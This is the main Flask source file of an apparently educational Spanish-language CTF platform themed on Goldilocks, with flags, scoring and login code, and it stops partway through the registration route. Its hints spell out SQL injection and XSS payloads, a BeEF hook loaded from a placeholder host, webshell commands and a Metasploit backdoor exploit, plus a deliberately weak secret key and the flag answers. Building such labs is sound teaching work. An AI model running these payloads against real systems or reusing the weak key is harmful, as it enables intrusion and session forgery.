"""
RicitosFlow CTF — Aplicación principal
Flask + SQLite · Plataforma educativa CTF
Universidad de Cundinamarca
⚠ SOLO PARA USO EDUCATIVO EN ENTORNOS CONTROLADOS

Narrativa: "Ricitos de Oro y los Tres Osos"
12 banderas · 3 fases · 900 puntos · 120 minutos
"""

import os
import time
import base64
import sqlite3
import hashlib
import subprocess
import mimetypes
from functools import wraps
from flask import (
    Flask, render_template, request, redirect, url_for,
    session, flash, send_from_directory, send_file, g, jsonify, make_response
)
from werkzeug.utils import secure_filename

import participants_store      # cuentas de participantes (operaciones seguras)
import cernicalo_lab           # prólogo «El Guardián del Cernícalo» (SQLi controlada)

# Windows no siempre registra .webp: sin esto el logo se sirve como octet-stream
mimetypes.add_type('image/webp', '.webp')

# ──────────────────────────────────────────────────────
# Configuración
# ──────────────────────────────────────────────────────
app = Flask(__name__)

# ⚠ Clave débil intencional (desafío Medium en PrivEsc / cookies)
app.secret_key = 'osito123'

BASE_DIR   = os.path.dirname(os.path.abspath(__file__))
DB_PATH    = os.environ.get('GOLDILOCKS_DB_PATH', os.path.join(BASE_DIR, 'goldilocks.db'))
UPLOAD_DIR = os.path.join(BASE_DIR, 'uploads')
FLAGS_DIR  = os.path.join(BASE_DIR, 'flags')
DOCS_DIR   = os.path.join(BASE_DIR, 'static', 'docs')

os.makedirs(UPLOAD_DIR, exist_ok=True)
os.makedirs(FLAGS_DIR,  exist_ok=True)
os.makedirs(DOCS_DIR,   exist_ok=True)

# Acceso de participantes y prólogo del Guardián: bases propias, independientes
# de goldilocks.db (que sigue siendo la de los retos y las puntuaciones).
PARTICIPANTS_DB_PATH = os.environ.get('RICITOS_PARTICIPANTS_DB_PATH',
                                      os.path.join(BASE_DIR, 'participants.db'))
CERNICALO_DB_PATH    = os.environ.get('RICITOS_CERNICALO_DB_PATH',
                                      os.path.join(BASE_DIR, 'cernicalo.db'))
AUTH_COOKIE          = 'rf_auth'

participants_store.init_db(PARTICIPANTS_DB_PATH)
cernicalo_lab.init_db(CERNICALO_DB_PATH)

# ──────────────────────────────────────────────────────
# Parámetros del juego
# ──────────────────────────────────────────────────────
GAME_SECONDS   = 120 * 60      # 120:00
HINT_PENALTY_S = 5 * 60        # -5 MIN por pista
HINT_PENALTY_P = 25           # -25 PTS por pista
WRONG_DETECT   = 8            # +8% detección por flag incorrecta
TOTAL_POINTS   = 900

# IP real de Metasploitable2 en el laboratorio host-only (retos 1, 4 y 10).
# Ajusta este valor si la VM toma otra IP por DHCP al recrearla.
LAB_TARGET_IP = os.environ.get('GOLDILOCKS_LAB_IP', '192.168.56.115')

# ──────────────────────────────────────────────────────
# Flags del CTF — 12 banderas, 3 fases
# ──────────────────────────────────────────────────────
FLAGS = {
    # Fase 1 · El Bosque · Reconocimiento — formato PIEZA{...}
    'nmap':          'PIEZA{osito_nmap_hosts_activos}',
    'dork':          'PIEZA{mama_dork_archivo_expuesto}',
    'dirb':          'PIEZA{papa_dirb_ruta_oculta}',
    'wireshark':     'PIEZA{ricitos_wireshark_credenciales}',
    # Fase 2 · La Casa · Explotación Web — formato PIEZA{...}
    'sqli_login':    'PIEZA{osito_sqli_bypass_login}',
    'sqli_medium':   'PIEZA{mama_sqli_burp_medium}',
    'xss_reflected': 'PIEZA{papa_xss_reflected_cookie}',
    'xss_stored':    'PIEZA{ricitos_xss_stored_beef_hook}',
    # Fase 3 · Las Habitaciones · Escalada — formato PIEZA{...}
    'webshell':      'PIEZA{papa_webshell_rce}',
    'metasploit':    'PIEZA{mama_metasploit_exploit}',
    'privesc':       'PIEZA{osito_privesc_root}',
    'stego':         'PIEZA{ricitos_steghide_final}',
}

# Prefijo de formato de bandera por fase (usado en la UI para mostrar el
# formato correcto en cada reto en vez de un CTF{...} genérico).
FLAG_PREFIX = {1: 'PIEZA', 2: 'PIEZA', 3: 'PIEZA'}

# 75 pts × 12 = 900
CHALLENGE_PTS = {k: 75 for k in FLAGS}

PHASES = [
    {'id': 1, 'name': 'La Cocina',        'tag': 'Reconocimiento',   'color': 'green'},
    {'id': 2, 'name': 'La Sala de Estar', 'tag': 'Explotación Web',   'color': 'gold'},
    {'id': 3, 'name': 'Las Habitaciones', 'tag': 'Escalada',          'color': 'red'},
]

# Metadatos de cada desafío (orden = orden de juego)
CHALLENGES_META = [
    # ── Fase 1 ──────────────────────────────────────────
    {'id': 'nmap', 'phase': 1, 'name': 'El Fondo de la Olla', 'icon': '🍜',
     'category': 'Nmap · Hosts activos', 'pts': 75, 'interactive': True,
     'endpoint': 'challenge_nmap',
     'brief': 'Escanea la red 192.168.56.0/24 e identifica los hosts activos y '
              'sus servicios. La huella está en el banner de un puerto no estándar '
              'del host correcto.',
     'hints': [
         'Empieza con un barrido de host: <code>nmap -sn 192.168.56.0/24</code>. '
         'Anota qué IPs responden.',
         'Sobre el host vivo lanza <code>nmap -sS -sV -p- 192.168.56.12</code>. '
         'Fíjate en el puerto <code>1337</code> y lee su banner.',
     ]},
    {'id': 'dork', 'phase': 1, 'name': 'Las Huellas en la Entrada', 'icon': '🔎',
     'category': 'Google Dorks · Archivo expuesto', 'pts': 75, 'interactive': True,
     'endpoint': 'challenge_dork',
     'brief': 'Un archivo interno quedó publicado sin querer. Usa operadores de '
              'búsqueda (<code>site:</code>, <code>filetype:</code>) para dar con él. '
              'La huella está en su contenido.',
     'hints': [
         'Prueba <code>site:goldilocks.ctf filetype:txt</code> o revisa '
         '<code>/robots.txt</code> para ver qué carpetas hay.',
         'El archivo se llama <code>informe_seguridad_osos.txt</code> y vive bajo '
         '<code>/static/docs/</code>.',
     ]},
    {'id': 'dirb', 'phase': 1, 'name': 'La Puerta Entornada', 'icon': '🚪',
     'category': 'Dirb · Ruta oculta', 'pts': 75, 'interactive': True,
     'endpoint': 'challenge_dirb',
     'brief': 'Hay una ruta del servidor que no está enlazada en ninguna página. '
              'Enumérala por fuerza bruta de directorios.',
     'hints': [
         '<code>dirb http://goldilocks.ctf/ /usr/share/wordlists/dirb/common.txt</code>. '
         'Busca códigos 200/301 fuera de lo común.',
         'La despensa de los osos está en <code>/despensa_secreta</code>.',
     ]},
    {'id': 'wireshark', 'phase': 1, 'name': 'Los Ojos que Vigilan', 'icon': '🛰️',
     'category': 'Wireshark · Credenciales', 'pts': 75, 'interactive': True,
     'endpoint': 'challenge_wireshark',
     'brief': 'Se capturó tráfico de la red de los osos. Alguien envió credenciales '
              'en texto claro. Descarga la captura y extrae la huella.',
     'hints': [
         'Abre la captura y filtra por <code>http.request.method == "POST"</code> '
         'o busca la cabecera <code>Authorization: Basic</code>.',
         'La cabecera <code>Authorization: Basic</code> lleva un valor Base64. '
         'Decodifícalo: <code>echo &lt;valor&gt; | base64 -d</code>.',
     ]},
    # ── Fase 2 ──────────────────────────────────────────
    {'id': 'sqli_login', 'phase': 2, 'name': 'El Tazón Demasiado Caliente', 'icon': '🥣',
     'category': 'SQLi · Bypass de login', 'pts': 75, 'interactive': True,
     'endpoint': 'challenge_sqli_login',
     'brief': 'El formulario de acceso concatena tu entrada directamente en la '
              'consulta SQL. Salta la autenticación sin conocer la contraseña.',
     'hints': [
         "Payload clásico en el usuario: <code>' OR '1'='1'#</code> "
         "(o <code>admin'--</code>).",
         'Al entrar como <code>admin</code> sin contraseña válida, el panel te '
         'muestra la huella.',
     ]},
    {'id': 'sqli_medium', 'phase': 2, 'name': 'La Cuchara de la Coincidencia', 'icon': '🥄',
     'category': 'SQLi Medium · Burp Suite', 'pts': 75, 'interactive': True,
     'endpoint': 'challenge_sqli_medium',
     'brief': 'El buscador de recetas filtra la comilla simple. Evádelo (comillas '
              'dobles, codificación) — interceptando la petición con Burp si hace falta '
              '— y saca la huella de la base de datos.',
     'hints': [
         'La comilla simple <code>\'</code> se elimina, pero la comilla doble '
         '<code>"</code> no. Prueba <code>" OR 1=1--</code>.',
         'La huella está en la columna <code>secret</code> de la tabla '
         '<code>recipes</code>: <code>" UNION SELECT name, secret FROM recipes--</code>.',
     ]},
    {'id': 'xss_reflected', 'phase': 2, 'name': 'La Cama de los Recuerdos', 'icon': '🪞',
     'category': 'XSS Reflejado · Cookie', 'pts': 75, 'interactive': True,
     'endpoint': 'challenge_xss_reflected',
     'brief': 'El saludo de la página refleja un parámetro sin sanear. Inyecta '
              '<code>&lt;script&gt;</code> y roba la cookie de sesión — está '
              'codificada en Base64.',
     'hints': [
         'Prueba <code>?nombre=&lt;script&gt;alert(document.cookie)&lt;/script&gt;</code>.',
         'La cookie <code>bear_session</code> es Base64. Decodifícala para leer la '
         'huella.',
     ]},
    {'id': 'xss_stored', 'phase': 2, 'name': 'El Cojín Equivocado', 'icon': '🪑',
     'category': 'XSS Almacenado · BeEF', 'pts': 75, 'interactive': True,
     'endpoint': 'challenge_xss_stored',
     'brief': 'El muro de recados guarda los comentarios tal cual. Deja un payload '
              'persistente que cargue el hook de BeEF. Cuando el oso administrador '
              'revise el muro, quedará enganchado.',
     'hints': [
         'Publica un comentario con <code>&lt;script src="http://TU_IP:3000/hook.js"&gt;'
         '&lt;/script&gt;</code>.',
         'El bot administrador revisa el muro cada minuto. Pulsa "Simular visita del '
         'oso admin": si hay un <code>&lt;script&gt;</code> guardado, BeEF engancha y '
         'aparece la huella.',
     ]},
    # ── Fase 3 ──────────────────────────────────────────
    {'id': 'webshell', 'phase': 3, 'name': 'Papá Oso Despierta', 'icon': '🐚',
     'category': 'Webshell · RCE', 'pts': 75, 'interactive': True,
     'endpoint': 'challenge_webshell',
     'brief': 'La galería de fotos del bosque no valida bien lo que subes. Sube una '
              'webshell, consigue ejecución de comandos y lee la huella del sistema.',
     'hints': [
         'Sube <code>shell.py</code> y ábrelo con <code>/uploads/shell.py?cmd=id</code>.',
         'La huella está en <code>/flags/papa_oso.txt</code>: '
         '<code>?cmd=cat /flags/papa_oso.txt</code>.',
     ]},
    {'id': 'metasploit', 'phase': 3, 'name': 'Mamá Osa Despierta', 'icon': '🎯',
     'category': 'Metasploit · Exploit', 'pts': 75, 'interactive': True,
     'endpoint': 'challenge_metasploit',
     'brief': 'El host Metasploitable 2 corre un servicio vulnerable conocido. Con '
              '<code>msfconsole</code> consigue una sesión y busca la huella en el '
              'sistema comprometido.',
     'hints': [
         'El puerto <code>6200</code> (vsftpd 2.3.4) tiene una backdoor. '
         '<code>use exploit/unix/ftp/vsftpd_234_backdoor</code>.',
         'Con la shell: <code>cat /home/msfadmin/mama_osa.flag</code>.',
     ]},
    {'id': 'privesc', 'phase': 3, 'name': 'La Firma del Osito', 'icon': '🔑',
     'category': 'PrivEsc · Root', 'pts': 75, 'interactive': True,
     'endpoint': 'challenge_privesc',
     'brief': 'Ya tienes una shell de usuario limitado. Escala a root revisando '
              'permisos <code>sudo</code> y binarios SUID mal configurados. La huella '
              'está en <code>/root/flag.txt</code>. (En esta plataforma: escala tu rol '
              'de sesión a <code>admin</code>.)',
     'hints': [
         'Enumera: <code>sudo -l</code> y <code>find / -perm -4000 -type f 2>/dev/null</code>. '
         'Aquí: la cookie de sesión guarda <code>role</code> sin cifrar.',
         'Cambia la cookie <code>role</code> a <code>admin</code> (F12 → Application → '
         'Cookies) o revisa <code>/admin/config</code> para firmar la sesión con '
         '<code>flask-unsign</code>.',
     ]},
    {'id': 'stego', 'phase': 3, 'name': 'El Secreto del Lienzo', 'icon': '🖼️',
     'category': 'Esteganografía · steghide', 'pts': 75, 'interactive': True,
     'endpoint': 'challenge_stego',
     'brief': 'La prueba final: una imagen del cuadro del pasillo esconde datos con '
              'esteganografía. Extráelos con <code>steghide</code> y cierra la '
              'historia.',
     'hints': [
         '<code>steghide extract -sf cuadro_del_pasillo.jpg</code>. Te pedirá una '
         'contraseña.',
         'La contraseña es el nombre de la protagonista en minúsculas y sin tildes: '
         '<code>ricitos</code>. Si no tienes steghide: '
         '<code>strings cuadro_del_pasillo.png | grep PIEZA</code>.',
     ]},
]

CH_BY_ID = {c['id']: c for c in CHALLENGES_META}

# ──────────────────────────────────────────────────────
# Piezas de la historieta (12 viñetas, una por desafío)
# Asociación temática entre la ilustración del reto y la viñeta, NO por orden
# de juego: el rompecabezas se arma luego en el minijuego.
# Imágenes: static/img/historieta/*.webp (copias optimizadas de los PNG
# originales de static/img/, que se conservan intactos).
# ──────────────────────────────────────────────────────
PIECES = {
    'dork':          {'n': 1,  'file': 'historieta_01_descubrimiento',     'title': 'El descubrimiento'},
    'dirb':          {'n': 2,  'file': 'historieta_02_la_entrada',         'title': 'La entrada'},
    'sqli_login':    {'n': 3,  'file': 'historieta_03_las_tres_sopas',     'title': 'Las tres sopas'},
    'sqli_medium':   {'n': 4,  'file': 'historieta_04_la_sopa_favorita',   'title': 'La sopa favorita'},
    'xss_stored':    {'n': 5,  'file': 'historieta_05_la_silla',           'title': 'La silla'},
    'xss_reflected': {'n': 6,  'file': 'historieta_06_la_siesta',          'title': 'La siesta'},
    'webshell':      {'n': 7,  'file': 'historieta_07_regreso_osos',       'title': 'El regreso de los osos'},
    'nmap':          {'n': 8,  'file': 'historieta_08_el_descubrimiento',  'title': 'Los osos descubren el desorden'},
    'metasploit':    {'n': 9,  'file': 'historieta_09_sillas_rotas',       'title': 'Las sillas rotas'},
    'wireshark':     {'n': 10, 'file': 'historieta_10_rizitos_descubierta', 'title': 'Ricitos descubierta'},
    'privesc':       {'n': 11, 'file': 'historieta_11_la_huida',           'title': 'La huida'},
    'stego':         {'n': 12, 'file': 'historieta_12_el_final',           'title': 'El final'},
}
assert set(PIECES) == set(FLAGS) and len({p['n'] for p in PIECES.values()}) == len(FLAGS)

# Retos que muestran la animación de recompensa: los 12. El registro de la
# pieza ocurre en todos; este conjunto solo controla la animación.
REWARD_ANIMATED = set(PIECES)
assert REWARD_ANIMATED == set(CH_BY_ID)

# ──────────────────────────────────────────────────────
# Base de datos
# ──────────────────────────────────────────────────────
def get_db():
    if 'db' not in g:
        g.db = sqlite3.connect(DB_PATH)
        g.db.row_factory = sqlite3.Row
    return g.db

@app.teardown_appcontext
def close_db(e=None):
    db = g.pop('db', None)
    if db:
        db.close()

def query_db(sql, args=(), one=False):
    cur = get_db().execute(sql, args)
    rv = cur.fetchall()
    return (rv[0] if rv else None) if one else rv

# ──────────────────────────────────────────────────────
# Progreso persistente (goldilocks.db)
# La base es la fuente de verdad: `scores` guarda las huellas registradas y
# `hint_unlocks` las pistas abiertas. La sesión de Flask solo es una copia que
# se rehidrata al entrar, así el dashboard y el marcador cuentan lo mismo.
# ──────────────────────────────────────────────────────
def init_progress_db():
    """Crea la tabla de pistas si falta. Idempotente; no borra datos."""
    db = sqlite3.connect(DB_PATH)
    try:
        db.execute("""
            CREATE TABLE IF NOT EXISTS hint_unlocks (
                id        INTEGER PRIMARY KEY AUTOINCREMENT,
                username  TEXT    NOT NULL,
                hint_key  TEXT    NOT NULL,
                pts       INTEGER NOT NULL,
                UNIQUE(username, hint_key)
            )""")
        # Colección de piezas de la historieta. `placed_at` queda para el
        # minijuego del rompecabezas (colocar ≠ desbloquear).
        db.execute("""
            CREATE TABLE IF NOT EXISTS puzzle_pieces (
                id          INTEGER PRIMARY KEY AUTOINCREMENT,
                username    TEXT    NOT NULL,
                challenge   TEXT    NOT NULL,
                piece       INTEGER NOT NULL,
                unlocked_at REAL    NOT NULL,
                placed_at   REAL,
                UNIQUE(username, challenge)
            )""")
        # Huellas registradas antes de existir la colección: su pieza se entrega
        # sin animación. Idempotente (INSERT OR IGNORE sobre la clave única).
        if db.execute("SELECT 1 FROM sqlite_master WHERE type='table' AND name='scores'").fetchone():
            now = time.time()
            for username, cid in db.execute(
                    'SELECT username, challenge FROM scores WHERE username IS NOT NULL').fetchall():
                if cid in PIECES:
                    db.execute('INSERT OR IGNORE INTO puzzle_pieces '
                               '(username, challenge, piece, unlocked_at) VALUES (?,?,?,?)',
                               (username, cid, PIECES[cid]['n'], now))
        db.commit()
    finally:
        db.close()

init_progress_db()

def unlock_piece(owner, cid):
    """Registra la pieza del reto para el participante. Devuelve True solo si
    es nueva. Se llama únicamente desde submit_flag tras validar la bandera en
    el servidor; ningún endpoint permite registrarla desde el navegador."""
    piece = PIECES.get(cid)
    if not piece:
        return False
    try:
        db = sqlite3.connect(DB_PATH)
        try:
            cur = db.execute('INSERT OR IGNORE INTO puzzle_pieces '
                             '(username, challenge, piece, unlocked_at) VALUES (?,?,?,?)',
                             (owner, cid, piece['n'], time.time()))
            db.commit()
            return cur.rowcount == 1
        finally:
            db.close()
    except sqlite3.Error:
        app.logger.exception('No se pudo guardar la pieza de %s', cid)
        return False

def piece_owned(owner, cid):
    row = query_db('SELECT 1 FROM puzzle_pieces WHERE username = ? AND challenge = ?',
                   (owner, cid), one=True)
    return row is not None

# ── Álbum en orden narrativo ──
# La viñeta k (1..12) se revela con la k-ésima pieza que consigue el jugador,
# sea cual sea el desafío: el orden sale de puzzle_pieces (unlocked_at, id),
# que ya existe y es de un solo registro por desafío, así que no hay saltos ni
# duplicados y no hace falta tabla ni migración. La columna `piece` conserva el
# número temático de PIECES y el álbum no la usa.
NARRATIVE = sorted(PIECES.values(), key=lambda p: p['n'])

def owned_sequence(owner):
    """Desafíos del participante en el orden en que consiguió sus piezas."""
    rows = query_db('SELECT challenge FROM puzzle_pieces WHERE username = ? '
                    'ORDER BY unlocked_at, id', (owner,))
    return [r['challenge'] for r in rows if r['challenge'] in PIECES][:len(NARRATIVE)]

def take_reward(cid):
    """Recompensa pendiente de mostrar en la página de `cid` (un solo uso).
    El aviso viaja en la sesión, pero se confirma contra la base: una cookie
    de sesión falsificada no puede inventar piezas. La viñeta mostrada es la
    que esta pieza reveló en el orden narrativo del álbum."""
    if session.get('reward_pending') != cid:
        return None
    session.pop('reward_pending', None)
    owner = score_owner()
    if cid not in REWARD_ANIMATED or not piece_owned(owner, cid):
        return None
    seq = owned_sequence(owner)
    if cid not in seq:
        return None
    return dict(NARRATIVE[seq.index(cid)], cid=cid, owned=len(seq), of=len(PIECES))

app.jinja_env.globals['take_reward'] = take_reward

# ── Alerta de respuesta incorrecta ──
# submit_flag la anota en la sesión SOLO cuando el servidor rechazó la bandera;
# la página del mismo reto la muestra una vez (base.html → _wrong_alert.html).
WRONG_ALERT_TTL = 30          # s: un aviso viejo no aparece en otra visita

def take_wrong(cid):
    w = session.get('wrong_pending')
    if not isinstance(w, dict):
        return False
    fresh = time.time() - float(w.get('t', 0)) < WRONG_ALERT_TTL
    if w.get('cid') != cid and fresh:
        return False                      # es de otro reto: se deja para él
    session.pop('wrong_pending', None)
    return w.get('cid') == cid and fresh

app.jinja_env.globals['take_wrong'] = take_wrong

# ──────────────────────────────────────────────────────
# VICTORIA FINAL — punto de conexión pendiente (sin ruta a propósito)
# La plantilla visual está en templates/victoria.html (victoria_final.png +
# victoria_sonic.mp3 vía rf-audio.js). NO se registra ninguna ruta hasta que
# exista el rompecabezas final: una URL sin esa validación permitiría ver la
# victoria sin haberla ganado.
# Cuando se implemente, la ruta deberá comprobar EN EL SERVIDOR, con el dueño
# de score_owner() (no la cookie de sesión):
#   1. las 12 huellas registradas en `scores`;
#   2. las 12 piezas en `puzzle_pieces`;
#   3. el rompecabezas resuelto y validado por su propio endpoint
#      (la regla concreta la define ese minijuego; aquí no se inventa).
# Solo entonces: render_template('victoria.html', pieces_owned=…, pieces_total=len(PIECES)).
#
# REQUISITO PENDIENTE — partida ganada y acceso al diario
# (documentado, NO implementado; no requiere cambios de base de datos todavía)
#   a. Cuando el servidor valide el rompecabezas (punto 3), debe registrar que
#      la partida está GANADA y DETENER el temporizador: guardar el instante de
#      la victoria para que time_remaining() y detection_level() dejen de
#      avanzar a partir de ahí (el tiempo restante mostrado queda congelado).
#      Ese estado lo fija solo el servidor tras la validación; nunca un
#      parámetro o campo que envíe el navegador.
#   b. game_over() debe ser falso para una partida ganada, de modo que
#      play_required deje entrar a /scoreboard (diario). Así el botón
#      «Finalizar aventura» de victoria.html lleva al diario sin redirigir a
#      /lose, aunque haya pasado el tiempo desde que ganó.
#   c. Se conservan las reglas actuales:
#        · partida en curso  → acceso normal mientras quede tiempo y la
#          detección sea < 100;
#        · partida perdida   → (tiempo agotado o detección ≥ 100 ANTES de
#          ganar) sigue redirigiendo a /lose; ganar no se puede marcar
#          después de haber perdido;
#        · sin partida       → redirige a index.
#   d. reset_game() debe limpiar el estado de partida ganada junto con el
#      cronómetro (las huellas guardadas se siguen restaurando como hoy).
# ──────────────────────────────────────────────────────

# Efectos de sonido de la tarjeta: etapa de reward-card.js → archivo en
# static/audio/ (sin extensión; .ogg y/o .mp3). Solo se anuncian al navegador
# los archivos que existen: sin audios, no hay peticiones.
#   libro_abrir (0,0 s): el reto se completó y la tarjeta sale del libro.
#   recompensa  (3,4 s): la tarjeta termina de girar y revela la viñeta.
# magic_suave dura ~3,1 s, así que termina antes de que empiece hadas_medio.
# Las etapas tarjeta_salida y tarjeta_giro quedan sin sonido.
REWARD_SOUNDS = {
    'libro_abrir': 'magic_suave_40-43s',
    'recompensa':  'hadas_medio_3-5s',
}
AUDIO_DIR = os.path.join(BASE_DIR, 'static', 'audio')

def reward_sounds():
    found = {}
    for name, base in REWARD_SOUNDS.items():
        urls = [url_for('static', filename=f'audio/{base}.{ext}')
                for ext in ('ogg', 'mp3') if os.path.isfile(os.path.join(AUDIO_DIR, f'{base}.{ext}'))]
        if urls:
            found[name] = urls
    return found

app.jinja_env.globals['reward_sounds'] = reward_sounds

def load_progress(username):
    """Huellas registradas y pistas abiertas de un participante, desde la base."""
    db = sqlite3.connect(DB_PATH)
    try:
        solved = [r[0] for r in db.execute(
            'SELECT challenge FROM scores WHERE username = ? ORDER BY id', (username,))
            if r[0] in FLAGS]
        hints = [r[0] for r in db.execute(
            'SELECT hint_key FROM hint_unlocks WHERE username = ? ORDER BY id', (username,))]
    finally:
        db.close()
    return solved, hints

def restore_progress(username):
    """Copia a la sesión el progreso guardado (huellas, pistas y su descuento)."""
    solved, hints = load_progress(username)
    session['solved'] = solved
    session['hints'] = hints
    session['penalty_points'] = len(hints) * HINT_PENALTY_P

def score_owner():
    """Nombre bajo el que se guardan los puntos: el de la cuenta autenticada
    (cookie rf_auth validada contra participants.db), no el de la cookie de
    sesión, que el reto privesc permite falsificar."""
    participant = current_participant()
    if participant:
        return participant['username']
    return session.get('username', 'ricitos')

# ──────────────────────────────────────────────────────
# Estado del juego (temporizador · detección · puntaje)
# ──────────────────────────────────────────────────────
def game_started():
    return 'game_start' in session

def start_game(username='ricitos', role='guest', guest=True):
    session['username']         = username
    session['role']             = role
    session['guest']            = guest
    session['game_start']       = time.time()
    session['penalty_seconds']  = 0
    session['penalty_points']   = 0
    session['detection_hits']   = 0
    session['solved']           = []
    session['hints']            = []          # ["nmap:0", "nmap:1", ...]
    session.setdefault('level', 'low')

def reset_game():
    keep_level = session.get('level', 'low')
    keep_user  = session.get('username', 'ricitos')
    keep_role  = session.get('role', 'guest')
    keep_guest = session.get('guest', True)
    session.clear()
    session['level'] = keep_level
    start_game(keep_user, keep_role, keep_guest)
    restore_progress(score_owner())      # el cronómetro se reinicia; las huellas guardadas no

def get_solved():
    return session.get('solved', [])

def get_score():
    raw = sum(CHALLENGE_PTS[k] for k in get_solved())
    return max(0, raw - session.get('penalty_points', 0))

def time_remaining():
    if not game_started():
        return GAME_SECONDS
    elapsed = time.time() - session['game_start']
    rem = GAME_SECONDS - elapsed - session.get('penalty_seconds', 0)
    return max(0, int(rem))

def detection_level():
    """0-100. Sube con el tiempo transcurrido y con cada flag incorrecta."""
    if not game_started():
        return 0
    elapsed = time.time() - session['game_start']
    by_time = (elapsed + session.get('penalty_seconds', 0)) / GAME_SECONDS * 100
    by_hits = session.get('detection_hits', 0) * WRONG_DETECT
    return max(0, min(100, int(by_time + by_hits)))

def game_over():
    return game_started() and (time_remaining() <= 0 or detection_level() >= 100)

@app.context_processor
def inject_game_state():
    solved = get_solved()
    return dict(
        g_started   = game_started(),
        g_guest     = session.get('guest', True),
        g_username  = session.get('username'),
        g_role      = session.get('role', 'guest'),
        g_level     = session.get('level', 'low'),
        g_remaining = time_remaining(),
        g_detection = detection_level(),
        g_score     = get_score(),
        g_total_pts = TOTAL_POINTS,
        g_solved    = solved,
        g_solved_n  = len(solved),
        g_total_ch  = len(FLAGS),
        g_over      = game_over(),
        PHASES      = PHASES,
        CHALLENGES  = CHALLENGES_META,
        hint_cost_min = HINT_PENALTY_S // 60,
        hint_cost_pts = HINT_PENALTY_P,
        lab_ip        = LAB_TARGET_IP,
        FLAG_PREFIX   = FLAG_PREFIX,
    )

# ──────────────────────────────────────────────────────
# Guardas
# ──────────────────────────────────────────────────────
def play_required(f):
    @wraps(f)
    def decorated(*args, **kwargs):
        if not game_started():
            return redirect(url_for('index'))
        if game_over():
            return redirect(url_for('lose'))
        return f(*args, **kwargs)
    return decorated

@app.after_request
def no_store_game_pages(resp):
    """Las páginas del juego llevan el tiempo restante incrustado (HUD).
    Sin esto, «atrás/adelante» del navegador las muestra desde su caché con el
    tiempo de entonces, como si se hubiera recuperado. Solo HTML con partida
    en curso; estáticos, audio e imágenes siguen cacheándose."""
    if resp.mimetype == 'text/html' and game_started() and 'Cache-Control' not in resp.headers:
        resp.headers['Cache-Control'] = 'no-store'
    return resp

def hint_key(cid, n):
    return f'{cid}:{n}'

def unlocked_hints(cid):
    return [int(h.split(':')[1]) for h in session.get('hints', []) if h.startswith(cid + ':')]

app.jinja_env.globals['unlocked_hints'] = unlocked_hints


def challenge_nav(cid):
    """Devuelve (anterior, siguiente) según el orden de CHALLENGES_META."""
    ids = [c['id'] for c in CHALLENGES_META]
    if cid not in ids:
        return None, None
    i = ids.index(cid)
    prev_ch = CHALLENGES_META[i - 1] if i > 0 else None
    next_ch = CHALLENGES_META[i + 1] if i < len(CHALLENGES_META) - 1 else None
    return prev_ch, next_ch

app.jinja_env.globals['challenge_nav'] = challenge_nav
app.jinja_env.globals['FLAG_PREFIX'] = FLAG_PREFIX

# ──────────────────────────────────────────────────────
# Desbloqueo secuencial de retos
# El reto N solo se puede jugar si el reto N-1 (según el orden de
# CHALLENGES_META) ya está resuelto. El primero siempre está abierto.
# ──────────────────────────────────────────────────────
_CHALLENGE_IDS       = [c['id'] for c in CHALLENGES_META]
_CHALLENGE_ENDPOINTS = {c['endpoint']: c['id'] for c in CHALLENGES_META}

def challenge_unlocked(cid, solved=None):
    if solved is None:
        solved = session.get('solved', [])
    if cid not in _CHALLENGE_IDS:
        return True
    i = _CHALLENGE_IDS.index(cid)
    return i == 0 or _CHALLENGE_IDS[i - 1] in solved

app.jinja_env.globals['challenge_unlocked'] = challenge_unlocked

@app.before_request
def enforce_sequential_unlock():
    cid = _CHALLENGE_ENDPOINTS.get(request.endpoint)
    if cid is None or not game_started():
        return  # no es un reto, o play_required ya se encarga de la sesión
    if not challenge_unlocked(cid):
        prev_id = _CHALLENGE_IDS[_CHALLENGE_IDS.index(cid) - 1]
        prev_name = CH_BY_ID.get(prev_id, {}).get('name', 'el reto anterior')
        flash(f'Todavía no has desbloqueado este reto — resuelve primero "{prev_name}".', 'warning')
        return redirect(url_for('dashboard'))

# ──────────────────────────────────────────────────────
# Acceso de participantes (participants.db)
# La identidad viaja en una cookie propia (HttpOnly) validada contra la base,
# no en la cookie de sesión de Flask, que el reto privesc permite falsificar.
# ──────────────────────────────────────────────────────
def current_participant():
    if 'participant' not in g:
        g.participant = participants_store.get_session_participant(
            PARTICIPANTS_DB_PATH, request.cookies.get(AUTH_COOKIE))
    return g.participant

def _login_response(participant_id, target):
    """Abre una sesión nueva para el participante y redirige."""
    participants_store.revoke_session(PARTICIPANTS_DB_PATH, request.cookies.get(AUTH_COOKIE))
    token = participants_store.create_session(PARTICIPANTS_DB_PATH, participant_id)
    resp = redirect(target)
    resp.set_cookie(AUTH_COOKIE, token, max_age=participants_store.SESSION_TTL,
                    httponly=True, samesite='Lax', secure=request.is_secure)
    return resp

def _begin_game(participant):
    """Arranca la partida con el sistema de progreso existente (sin cambios)."""
    start_game(username=participant['username'], role='guest', guest=True)
    restore_progress(participant['username'])
    flash('La partida ha comenzado. Los osos volverán en 120 minutos.', 'info')

# ──────────────────────────────────────────────────────
# Portada / arranque de partida
# ──────────────────────────────────────────────────────
@app.route('/')
def index():
    if game_started() and not game_over():
        return redirect(url_for('dashboard'))
    if current_participant():
        return redirect(url_for('guardian'))
    tab = request.args.get('tab')
    return render_template('index.html', tab=tab if tab in ('login', 'registro') else 'login')

@app.route('/login', methods=['POST'])
def login():
    username = request.form.get('username', '').strip()
    password = request.form.get('password', '')
    participant = participants_store.authenticate(PARTICIPANTS_DB_PATH, username, password)
    if not participant:
        flash('Usuario o contraseña incorrectos.', 'danger')
        return render_template('index.html', tab='login', form_user=username)
    session.clear()                       # sin restos de una partida anterior en este navegador
    if participants_store.prologue_cleared(PARTICIPANTS_DB_PATH, participant['id']):
        # El Guardián ya lo dejó pasar antes: directo al mapa, sin repetir el prólogo
        _begin_game(participant)
        return _login_response(participant['id'], url_for('dashboard'))
    return _login_response(participant['id'], url_for('guardian'))

@app.route('/registro', methods=['POST'])
def register():
    username = request.form.get('username', '').strip()
    password = request.form.get('password', '')
    confirm  = request.form.get('confirm', '')
    error = participants_store.validate_registration(username, password, confirm)
    if not error:
        # Nombres con puntuaciones históricas (invitados anteriores) quedan reservados
        # para que nadie herede puntos ajenos. Solo lectura sobre goldilocks.db.
        legacy = query_db('SELECT 1 FROM scores WHERE lower(username) = lower(?) LIMIT 1',
                          (username,), one=True)
        if legacy and not participants_store.username_exists(PARTICIPANTS_DB_PATH, username):
            error = 'Ese nombre ya aparece en el marcador. Elige otro.'
    if not error:
        pid, error = participants_store.create_participant(PARTICIPANTS_DB_PATH, username, password)
    if error:
        flash(error, 'danger')
        return render_template('index.html', tab='registro', form_user=username)
    session.clear()
